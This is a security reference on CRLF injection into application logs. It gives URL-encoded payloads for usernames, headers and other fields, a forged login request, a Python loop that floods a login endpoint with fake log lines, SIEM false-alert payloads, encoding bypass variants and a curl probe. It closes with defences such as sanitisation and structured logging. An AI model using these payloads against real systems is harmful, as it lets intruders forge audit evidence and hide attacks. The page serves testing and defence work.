# CRLF Injection into Log Files — Audit Trail Manipulation

## Overview

CRLF injection into logs: user-controlled input with `\r\n` written without sanitization → attacker terminates current log line, injects fake entries. Impact: corrupt audit trails, plant false evidence, trigger SIEM false alerts, hide attacks in noise, exploit downstream log processors.

## Attack Patterns

### Basic Log Line Injection

```
Username: admin%0d%0a[2026-03-15 10:30:45] INFO: User admin granted superadmin role by system
```

Result in logs:
```
[2026-03-15 10:30:44] WARN: Failed login for user: admin
[2026-03-15 10:30:45] INFO: User admin granted superadmin role by system
```

Second line entirely forged but appears legitimate.

### Injection Points

| Field | Payload Example | Commonly Logged |
|-------|----------------|----------------|
| Username | `admin%0d%0a[timestamp] INFO: ...` | Yes |
| Search query | `term%0d%0a[timestamp] INFO: ...` | Yes |
| User-Agent | `Mozilla/5.0%0d%0a[timestamp] INFO: ...` | Yes |
| Referer | `https://legit.com%0d%0a[timestamp] INFO: ...` | Yes |
| X-Forwarded-For | `1.2.3.4%0d%0a[timestamp] INFO: ...` | Yes |
| File upload name | `doc.pdf%0d%0a[timestamp] INFO: ...` | Sometimes |
| Comment/message | `Hello%0d%0a[timestamp] INFO: ...` | Yes |

### Forging Admin Actions

```
POST /login HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=attacker%0d%0a[2026-03-15%2010:30:45]%20INFO:%20Admin%20user%20'root'%20exported%20database%20backup%20(routine%20maintenance)&password=wrong
```

### Hiding Real Attacks

```python
import requests

target = "https://target.example.com/login"
for i in range(1000):
    fake_entry = f"%0d%0a[2026-03-15 10:{i//60:02d}:{i%60:02d}] INFO: User user{i} logged in successfully from 192.168.1.{i%256}"
    requests.post(target, data={
        "username": f"probe{fake_entry}",
        "password": "test"
    })
```

### Triggering SIEM False Alerts

```
username=test%0d%0a[2026-03-15 10:30:45] CRITICAL: SQL injection detected from 10.0.0.1 - blocked%0d%0a[2026-03-15 10:30:46] CRITICAL: Brute force detected from 10.0.0.2 - blocked
```

Repeated false alerts → alert fatigue.

## Testing Methodology

1. Identify logged fields — test CRLF in HTTP response headers as proxy for same sanitization gap
2. Inject CRLF probe:
   ```bash
   curl -si "https://target.example.com/login" \
     -d "username=testuser%0d%0aINJECTED_LOG_LINE&password=test"
   ```
3. Verify in accessible logs (admin panel, Kibana) — search for `INJECTED_LOG_LINE`
4. Test encoding variants:
   - `%0d%0a` — URL-encoded CRLF
   - `%0a` — LF only (Unix)
   - `%0d` — CR only
   - `\r\n` — literal escape sequences
   - `%E5%98%8A%E5%98%8D` — Unicode CRLF (bypasses some filters)

## Impact Assessment

| Impact | Description | Severity |
|--------|-------------|----------|
| Audit trail manipulation | Forge entries for false evidence/alibis | High |
| Evidence destruction | Bury attacks in thousands of fake entries | High |
| SIEM manipulation | Trigger false alerts → alert fatigue | Medium |
| Log parser exploitation | Inject payloads targeting ETL/SIEM | High |
| Compliance violation | Unreliable audit logs violate PCI DSS, SOX, HIPAA | Medium |

## Key Takeaways

- CRLF injection possible whenever user input logged without newline sanitization
- Forged entries indistinguishable from legitimate ones
- Impact extends to downstream SIEM rules, log parsers, compliance auditing
- Defense: strip/encode `\r\n` from all user input before logging; use structured logging (JSON) with proper escaping; implement log integrity verification (append-only, crypto chaining)
